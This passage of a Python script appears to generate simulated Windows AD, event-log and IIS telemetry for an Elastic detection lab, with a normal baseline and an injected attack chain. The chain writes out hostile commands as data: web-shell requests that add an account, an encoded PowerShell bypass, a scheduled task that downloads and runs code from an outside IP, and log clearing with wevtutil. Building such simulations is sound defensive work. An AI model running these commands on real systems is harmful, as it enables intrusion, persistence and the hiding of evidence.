    drawn from the diurnal weights.

    Weighted sampling is used deliberately instead of dividing the count per
    hour and rounding: with rounding, small counts (say 5/day) round to 0 in
    every hour and no events are produced at all.
    """
    if target_count <= 0:
        return []
    weights = [hourly_weight(h) for h in range(24)]
    hours = random.choices(range(24), weights=weights, k=target_count)
    out = [day_start + timedelta(hours=h,
                                 minutes=random.randint(0, 59),
                                 seconds=random.randint(0, 59))
           for h in hours]
    out.sort()
    return out


def internal_ip() -> str:
    return "10.10." + str(random.randint(1, 30)) + "." + str(random.randint(10, 250))


# ==========================================================================
# BASELINE
# ==========================================================================

def baseline_security(day_start: datetime, count: int) -> list[Doc]:
    """Normal AD activity.

    Deliberately includes a FEW logon failures from legitimate users (mistyped
    passwords) so the ML job has something to compare against. Without them the
    only failures in the whole dataset come from the attack chain, and the
    model has no baseline at all.
    """
    docs: list[Doc] = []
    for ts in spread_over_day(day_start, count):
        user = random.choice(NORMAL_USERS)
        ws = random.choice(WORKSTATIONS)
        src = internal_ip()
        # 3 = Network, 2 = Interactive, 10 = RemoteInteractive (RDP)
        ltype = random.choice([3, 3, 3, 2, 10])
        tlid = logon_id()

        # Kerberos TGT first, then the logon -- the genuine order in an AD domain
        docs.append(ev_4768(ts, user, src))
        docs.append(ev_4624(ts + timedelta(seconds=1), user, ltype,
                            src_ip=src, workstation=ws, target_logon_id=tlid))

        if random.random() < 0.35:
            docs.append(ev_4769(ts + timedelta(seconds=random.randint(2, 30)),
                                user, random.choice(["DC01$", "WEB-PROD-01$",
                                                     "cifs/DC01." + DOMAIN_DNS]),
                                src))
        if random.random() < 0.25:
            docs.append(ev_4634(ts + timedelta(minutes=random.randint(5, 180)),
                                user, ltype, target_logon_id=tlid))
        if random.random() < 0.10:
            docs.append(ev_4647(ts + timedelta(minutes=random.randint(5, 180)), user))
        # the occasional mistyped password, on both the NTLM and Kerberos paths
        if random.random() < 0.03:
            t2 = ts + timedelta(minutes=random.randint(1, 10))
            if random.random() < 0.5:
                docs.append(ev_4625(t2, user, ltype, src_ip=src, workstation=ws))
            else:
                docs.append(ev_4771(t2, user, src))
        if random.random() < 0.02:
            docs.append(ev_4776(ts + timedelta(seconds=5), user, ws))
        # a legitimate admin who genuinely holds high privileges
        if random.random() < 0.02:
            docs.append(ev_4672(ts + timedelta(seconds=2), "Administrator"))
    return docs


def baseline_system(day_start: datetime, count: int) -> list[Doc]:
    """Routine System channel activity (services starting and stopping)."""
    docs: list[Doc] = []
    services = ["Windows Update", "Windows Defender Antivirus Service",
                "Print Spooler", "Task Scheduler", "DNS Server",
                "Netlogon", "Windows Time"]
    for ts in spread_over_day(day_start, count):
        host = random.choice([DC_FQDN, WEB_FQDN])
        docs.append(ev_7036(ts, random.choice(services),
                            random.choice(["running", "stopped"]), computer=host))
    if count > 0:
        docs.append(ev_6005(day_start + timedelta(hours=3, minutes=12)))
    return docs


def baseline_application(day_start: datetime, count: int) -> list[Doc]:
    docs: list[Doc] = []
    for ts in spread_over_day(day_start, count):
        provider, code, level, msg = random.choice(APP_NOISE)
        docs.append(ev_application(ts, provider, code, level, msg,
                                   computer=random.choice([DC_FQDN, WEB_FQDN])))
    return docs


def baseline_iis(day_start: datetime, count: int) -> list[str]:
    """Normal HTTP traffic hitting IIS."""
    lines: list[str] = []
    for ts in spread_over_day(day_start, count):
        stem, query = random.choice(IIS_PATHS)
        method = "POST" if stem.endswith("Login.aspx") else "GET"
        status = 200
        r = random.random()
        if r < 0.06:
            status = 304
        elif r < 0.09:
            status = 404
        elif r < 0.10:
            status = 302
        user = random.choice(NORMAL_USERS + [None, None, None])
        lines.append(iis_line(
            ts, method, stem, query, internal_ip(),
            random.choice(USER_AGENTS),
            "https://webapp.corp.example/" if random.random() < 0.6 else None,
            status,
            username=(DOMAIN_NETBIOS + "\\" + user) if user else None,
        ))
    return lines


# --------------------------------------------------------------------------
# Automated scanning noise against IIS. This is always present on a real web
# server: bots probing well-known paths. Not a full attack chain, but it
# matters -- without it the baseline is unrealistically clean.
# --------------------------------------------------------------------------
SCANNER_PROBES = [
    ("/.env", "", 404),
    ("/.git/config", "", 404),
    ("/phpinfo.php", "", 404),
    ("/wp-login.php", "", 404),
    ("/admin/config.php", "", 403),
    ("/cgi-bin/test.cgi", "", 404),
    ("/xmlrpc.php", "", 404),
    ("/actuator/health", "", 404),
]
SCANNER_AGENTS = [
    "Mozilla/5.0 zgrab/0.x",
    "Go-http-client/1.1",
    "python-requests/2.31.0",
    "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)",
]


def baseline_iis_scanning(day_start: datetime, count: int,
                          scanner_ips: list[str]) -> list[str]:
    lines: list[str] = []
    for ts in spread_over_day(day_start, count):
        stem, query, status = random.choice(SCANNER_PROBES)
        lines.append(iis_line(ts, "GET", stem, query,
                              random.choice(scanner_ips),
                              random.choice(SCANNER_AGENTS), None, status,
                              substatus=0, win32_status=2))
    return lines


# ==========================================================================
# ATTACK CHAIN
# --------------------------------------------------------------------------
# The story continues the one in checkpoint_log_generator.py: the attacker
# breaks through the public web application (visible in Check Point IPS and
# nginx), lands on WEB-PROD-01 (IIS + 4688), then moves to the DC
# (Kerberos/NTLM brute force -> successful logon -> privileges -> persistence
# -> covering tracks).
# ==========================================================================

# Living-off-the-land command lines. The formatting follows normal
# cmd.exe/powershell.exe convention; this is what lands in the CommandLine
# field of event 4688 when the GPO "Include command line in process creation
# events" is enabled.
POST_EXPLOIT_CMDS = [
    ("C:\\Windows\\System32\\cmd.exe", "cmd.exe /c whoami /all"),
    ("C:\\Windows\\System32\\cmd.exe", "cmd.exe /c net user /domain"),
    ("C:\\Windows\\System32\\cmd.exe", "cmd.exe /c net group \"Domain Admins\" /domain"),
    ("C:\\Windows\\System32\\net.exe", "net.exe use \\\\DC01\\C$"),
    ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
     "powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"),
    ("C:\\Windows\\System32\\nltest.exe", "nltest.exe /domain_trusts /all_trusts"),
]

WEB_SHELL_REQUESTS = [
    ("/app/upload/report.aspx", "cmd=whoami"),
    ("/app/upload/report.aspx", "cmd=net+user+svc-helpdesk+P%40ssw0rd123+%2Fadd"),
    ("/app/upload/report.aspx", "cmd=ipconfig+%2Fall"),
]


def attack_chain(start_ts: datetime, failed_attempts: int, target_user: str,
                 backdoor_account: str,
                 attacker_ip: str) -> tuple[list[Doc], list[Doc], list[str]]:
    """Return (security_docs, system_docs, iis_lines)."""
    sec: list[Doc] = []
    sysd: list[Doc] = []
    iis: list[str] = []
    t = start_ts

    # --- Initial Access: the web shell is reached through IIS (T1505.003) ---
    for stem, query in WEB_SHELL_REQUESTS:
        t += timedelta(seconds=random.randint(3, 20))
        iis.append(iis_line(t, "GET", stem, query, attacker_ip,
                            "python-requests/2.31.0", None, 200,
                            time_taken=random.randint(40, 300)))

    # --- Execution: child processes of w3wp.exe on the web server (T1059) ---
    # A ParentProcessName of w3wp.exe is the IIS worker process; that is the
    # classic indicator of execution through a web shell.
    for exe, cmdline in POST_EXPLOIT_CMDS:
        t += timedelta(seconds=random.randint(5, 25))
        sec.append(ev_4688(t, "svc-iis", exe, cmdline,
                           "C:\\Windows\\System32\\inetsrv\\w3wp.exe",
                           computer=WEB_FQDN))

    # --- Discovery: group membership enumeration (T1069) -------------------
    t += timedelta(seconds=random.randint(10, 40))
    sec.append(ev_4798(t, "svc-iis", "Administrator",
                       "C:\\Windows\\System32\\net.exe"))

    # --- Credential Access: brute force against the DC (T1110) -------------
    # Two protocols at once, the way real tooling does it: Kerberos (4771) and
    # NTLM (4625 + 4776). This is what produces the failure spike on the DC.
    for i in range(failed_attempts):
        t += timedelta(seconds=random.randint(1, 6))
        user = random.choice(SPRAY_USERS)
        if i % 3 == 0:
            sec.append(ev_4771(t, user, attacker_ip))
        else:
            sec.append(ev_4625(t, user, 3, src_ip=attacker_ip,
                               workstation=WEB_HOST, sub_status="0xc0000064"))
            sec.append(ev_4776(t, user, WEB_HOST, status="0xc0000064"))

    # a legitimate account gets locked out as collateral damage of the spray
    t += timedelta(seconds=random.randint(2, 8))
    sec.append(ev_4625(t, target_user, 3, src_ip=attacker_ip,
                       workstation=WEB_HOST, sub_status="0xc0000234"))
    sec.append(ev_4740(t + timedelta(seconds=1), target_user, WEB_HOST))

    # --- Kerberoasting: RC4 service ticket for an SPN (T1558.003) ----------
    t += timedelta(seconds=random.randint(5, 20))
    sec.append(ev_4769(t, "svc-iis", "svc-sql", attacker_ip, weak_crypto=True))

    # --- Credential Access succeeds ---------------------------------------
    t += timedelta(seconds=random.randint(5, 15))
    tlid = logon_id()
    sec.append(ev_4768(t, "svc-sql", attacker_ip))
    sec.append(ev_4624(t + timedelta(seconds=1), "svc-sql", 3,
                       src_ip=attacker_ip, workstation=WEB_HOST,
                       elevated=True, target_logon_id=tlid))

    # --- Privilege Escalation (T1078) -------------------------------------
    t += timedelta(seconds=random.randint(2, 8))
    sec.append(ev_4672(t, "svc-sql", subject_logon_id=tlid))

    # --- Persistence: create an account, add it to Domain Admins
    #     (T1136 / T1098) ---------------------------------------------------
    t += timedelta(seconds=random.randint(10, 30))
    sec.append(ev_4720(t, "svc-sql", backdoor_account))
    t += timedelta(seconds=random.randint(3, 10))
    sec.append(ev_4728(
        t, "svc-sql", "Domain Admins",
        "CN=" + backdoor_account + ",CN=Users,DC=corp,DC=example",
        DOMAIN_SID + "-1205", group_rid=512))

    # --- Persistence: service + scheduled task (T1543.003 / T1053.005) -----
    t += timedelta(seconds=random.randint(10, 30))
    sysd.append(ev_7045(t, "WinDefendUpdate",
                        "C:\\Windows\\Temp\\svchost32.exe",
                        computer=WEB_FQDN))
    t += timedelta(seconds=random.randint(5, 20))
    sec.append(ev_4698(t, "svc-sql", "\\Microsoft\\Windows\\UpdateOrchestrator\\ReviewTask",
                       "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                       "-NoProfile -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://203.0.113.45/a')",
                       computer=WEB_FQDN))

    # --- Defense Evasion: clear the Security log (T1070.001) ---------------
    t += timedelta(seconds=random.randint(20, 60))
    sec.append(ev_4688(t, "svc-sql", "C:\\Windows\\System32\\wevtutil.exe",
                       "\"C:\\Windows\\system32\\wevtutil.exe\" cl Security",
                       "C:\\Windows\\System32\\cmd.exe", computer=WEB_FQDN))
    t += timedelta(seconds=random.randint(1, 5))
    sec.append(ev_1102(t, "svc-sql", computer=WEB_FQDN))

    return sec, sysd, iis


# ==========================================================================
# Shipping to Elasticsearch
# --------------------------------------------------------------------------
# Documents are written DIRECTLY into the official integration data streams.
# The integration's index template installs its own index.default_pipeline, so
# parsing is done by Elastic's OFFICIAL pipeline -- there is no hand-written
# pipeline anywhere in this project.
# ==========================================================================

def bulk_push(batches: list[tuple[str, list[Doc]]], es_host: str,
              es_api_key: str | None = None, es_user: str | None = None,
              es_pass: str | None = None, verify_tls: bool = True,
              batch_size: int = 500) -> None:
    """batches: list of (data_stream_name, [document, ...])."""
    url = es_host.rstrip("/") + "/_bulk"
    headers: dict[str, str] = {"Content-Type": "application/x-ndjson"}
    if es_api_key:
        headers["Authorization"] = "ApiKey " + es_api_key
    elif es_user and es_pass:
        token = base64.b64encode((es_user + ":" + es_pass).encode()).decode()
        headers["Authorization"] = "Basic " + token

    ctx = ssl.create_default_context()
    if not verify_tls:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE

    grand_sent = 0
    grand_err = 0
    for ds_name, docs in batches:
        if not docs:
            continue
        sent = 0
        errors = 0
        shown = 0
        for i in range(0, len(docs), batch_size):
            chunk = docs[i:i + batch_size]
            lines: list[str] = []
            for doc in chunk:
                lines.append(json.dumps({"create": {"_index": ds_name}}))
                lines.append(json.dumps(doc, ensure_ascii=False))
            body = ("\n".join(lines) + "\n").encode("utf-8")
            req = urllib.request.Request(url, data=body, headers=headers,
                                         method="POST")
            with urllib.request.urlopen(req, context=ctx) as resp:
                result = json.loads(resp.read().decode())
            sent += len(chunk)
            if result.get("errors"):
                for item in result.get("items", []):
                    res = item.get("create", item.get("index", {}))
                    if res.get("error"):
                        errors += 1
                        if shown < 3:
                            shown += 1
                            print("      ERROR:", json.dumps(res["error"])[:400])
        grand_sent += sent
        grand_err += errors
        flag = "  <-- ERRORS" if errors else ""
        print("    -> %-40s %5d docs, %d error(s)%s" % (ds_name, sent, errors, flag))
    print("[+] Sent %d documents in total, %d error(s)" % (grand_sent, grand_err))
    if grand_err:
        print("[!] Errors usually mean the integration package is not installed")
        print("    in Fleet (its index template and default_pipeline are missing).")
        print("    Run: python3 deploy_elastic_assets.py --step packages")


def write_iis_file(path: str, lines: list[str], first_ts: datetime) -> None:
    """Write a complete IIS log file, including the genuine W3C headers."""
    p = Path(path)
    if p.parent != Path(""):
        p.parent.mkdir(parents=True, exist_ok=True)
    with p.open("w", encoding="utf-8", newline="\r\n") as f:
        f.write("#Software: Microsoft Internet Information Services 10.0\n")
        f.write("#Version: 1.0\n")
        f.write("#Date: " + first_ts.strftime("%Y-%m-%d %H:%M:%S") + "\n")
        f.write("#Fields: " + IIS_FIELDS + "\n")
        for line in lines:
            f.write(line + "\n")
    print("[+] Wrote %d IIS lines to %s (full W3C format with headers)" %
          (len(lines), p))


# ==========================================================================
# CLI
# ==========================================================================

def main() -> None:
    ap = argparse.ArgumentParser(
        description="Windows / on-prem AD and IIS log generator "
                    "(native Winlogbeat and IIS W3C formats, parsed by the "
                    "official Elastic integration pipelines)")

    ap.add_argument("--days-back", type=int, default=5,
                    help="Days of baseline history to generate (ML job training data)")
    ap.add_argument("--security-per-day", type=int, default=180,
                    help="Normal AD logon sessions per day (each yields several events)")
    ap.add_argument("--system-per-day", type=int, default=40)
    ap.add_argument("--application-per-day", type=int, default=25)
    ap.add_argument("--iis-per-day", type=int, default=400)
    ap.add_argument("--iis-scan-per-day", type=int, default=30,
                    help="Bot scanning noise against IIS per day")

    ap.add_argument("--failed-attempts", type=int, default=25,
                    help="Number of failed credential attempts in the attack chain")
    ap.add_argument("--attack-instances", type=int, default=1)
    ap.add_argument("--attack-minutes-ago", type=int, default=3,
                    help="How many minutes before now the attack chain is placed "
                         "(default 3, which falls inside the rule window 'from: now-10m')")
    ap.add_argument("--attack-spread", choices=["recent", "scattered"],
                    default="recent",
                    help="'recent': close to now, so scheduled rules fire. "
                         "'scattered': spread across --days-back, giving a richer "
                         "ML baseline but NOT firing scheduled rules.")

    ap.add_argument("--skip-baseline", action="store_true")
    ap.add_argument("--skip-attack", action="store_true")
    ap.add_argument("--skip-iis", action="store_true")

    ap.add_argument("--push", action="store_true")
    ap.add_argument("--es-host")
    ap.add_argument("--es-api-key")
    ap.add_argument("--es-user")
    ap.add_argument("--es-pass")
    ap.add_argument("--namespace", default="seclab",
                    help="Data stream namespace (logs-<dataset>-<namespace>)")
    ap.add_argument("--no-verify-tls", action="store_true")
    ap.add_argument("--batch-size", type=int, default=500)

    ap.add_argument("--iis-file", help="Write the IIS access log to a real W3C file")
    ap.add_argument("--dump-json",
                    help="Write every winlog document to an NDJSON file (archive/inspection)")
    ap.add_argument("--dry-run", action="store_true",
                    help="Print a sample of each log type, then stop")
    ap.add_argument("--seed", type=int, default=None)

    args = ap.parse_args()
    if args.seed is not None:
        random.seed(args.seed)

    now = datetime.now(timezone.utc)
    sec_docs: list[Doc] = []
    sys_docs: list[Doc] = []
    app_docs: list[Doc] = []
    iis_lines: list[str] = []
    scanner_ips = ["203.0.113.45", "203.0.113.2", "203.0.113.33",
                   "198.51.100.172"]

    if not args.skip_baseline:
        for d in range(args.days_back, 0, -1):
            day = (now - timedelta(days=d)).replace(hour=0, minute=0, second=0,
                                                    microsecond=0)
            sec_docs += baseline_security(day, args.security_per_day)
            sys_docs += baseline_system(day, args.system_per_day)
            app_docs += baseline_application(day, args.application_per_day)
            if not args.skip_iis:
                iis_lines += baseline_iis(day, args.iis_per_day)
                iis_lines += baseline_iis_scanning(day, args.iis_scan_per_day,
                                                   scanner_ips)
        print("[i] Baseline over %d day(s): security=%d system=%d application=%d iis=%d" %
              (args.days_back, len(sec_docs), len(sys_docs), len(app_docs),
               len(iis_lines)))

    if not args.skip_attack:
        n_sec = n_sys = n_iis = 0
        for i in range(args.attack_instances):
            if args.attack_spread == "scattered" and args.days_back > 0:
                start = now - timedelta(days=random.uniform(0.5, args.days_back))
            else:
                start = (now - timedelta(minutes=args.attack_minutes_ago)
                         - timedelta(minutes=i * 6))
            s, y, w = attack_chain(
                start, args.failed_attempts,
                target_user=random.choice(NORMAL_USERS),
                backdoor_account="svc-helpdesk" + str(i) if i else "svc-helpdesk",
                attacker_ip=ATTACKER_PIVOT_IP)
            sec_docs += s
            sys_docs += y
            n_sec += len(s)
            n_sys += len(y)
            if not args.skip_iis:
                iis_lines += w
                n_iis += len(w)
        print("[i] Attack chain x%d (%s): security=%d system=%d iis=%d" %
              (args.attack_instances, args.attack_spread, n_sec, n_sys, n_iis))

    sec_docs.sort(key=lambda d: d["@timestamp"])
    sys_docs.sort(key=lambda d: d["@timestamp"])
    app_docs.sort(key=lambda d: d["@timestamp"])
    iis_lines.sort()

    total = len(sec_docs) + len(sys_docs) + len(app_docs) + len(iis_lines)
    print("[i] Total: %d events | %s" % (total, SIM_TAG))

    if args.dry_run:
        def show(label: str, items: list[Doc], n: int = 2) -> None:
            print("\n" + "=" * 70 + "\n" + label + "  (" + str(len(items)) + " total)\n" + "=" * 70)
            for it in items[:n]:
                print(json.dumps(it, indent=2, ensure_ascii=False))
        show("logs-system.security-" + args.namespace, sec_docs)
        show("logs-system.system-" + args.namespace, sys_docs, 1)
        show("logs-system.application-" + args.namespace, app_docs, 1)
        print("\n" + "=" * 70 + "\nlogs-iis.access-" + args.namespace +
              "  (" + str(len(iis_lines)) + " total)\n" + "=" * 70)
        print("#Fields: " + IIS_FIELDS)
        for line in iis_lines[:5]:
            print(line)
        return

    if args.iis_file and iis_lines:
        write_iis_file(args.iis_file, iis_lines, now - timedelta(days=args.days_back))

    if args.dump_json:
        p = Path(args.dump_json)
        with p.open("w", encoding="utf-8") as f:
            for doc in sec_docs + sys_docs + app_docs:
                f.write(json.dumps(doc, ensure_ascii=False) + "\n")
        print("[+] Wrote %d winlog documents to %s" %
              (len(sec_docs) + len(sys_docs) + len(app_docs), p))

    if args.push:
        if not args.es_host:
            raise SystemExit("--push requires --es-host")
        ns = args.namespace
        print("[i] Pushing to %s (namespace=%s)" % (args.es_host, ns))
        batches = [
            ("logs-system.security-" + ns, sec_docs),
            ("logs-system.system-" + ns, sys_docs),
            ("logs-system.application-" + ns, app_docs),
        ]
        if iis_lines and not args.skip_iis:
            # IIS: the official pipeline reads the raw line from `message`.
            iis_docs = [{
                "@timestamp": iso_z(now),
                "message": line,
                "host": {"name": WEB_FQDN},
                "tags": [LAB_TAG, SIM_TAG],
                "labels": {"sim_run_id": SIM_RUN_ID, "lab_tag": LAB_TAG},
            } for line in iis_lines]
            batches.append(("logs-iis.access-" + ns, iis_docs))
        bulk_push(batches, args.es_host, args.es_api_key, args.es_user,
                  args.es_pass, verify_tls=not args.no_verify_tls,
                  batch_size=args.batch_size)
        print("[+] Filter this run in Discover:   tags: \"" + SIM_TAG + "\"")
        print("[+] Filter every lab run:          tags: \"" + LAB_TAG + "\"")
    else:
        print("[i] --push not set, nothing was sent to Elasticsearch.")


if __name__ == "__main__":
    main()
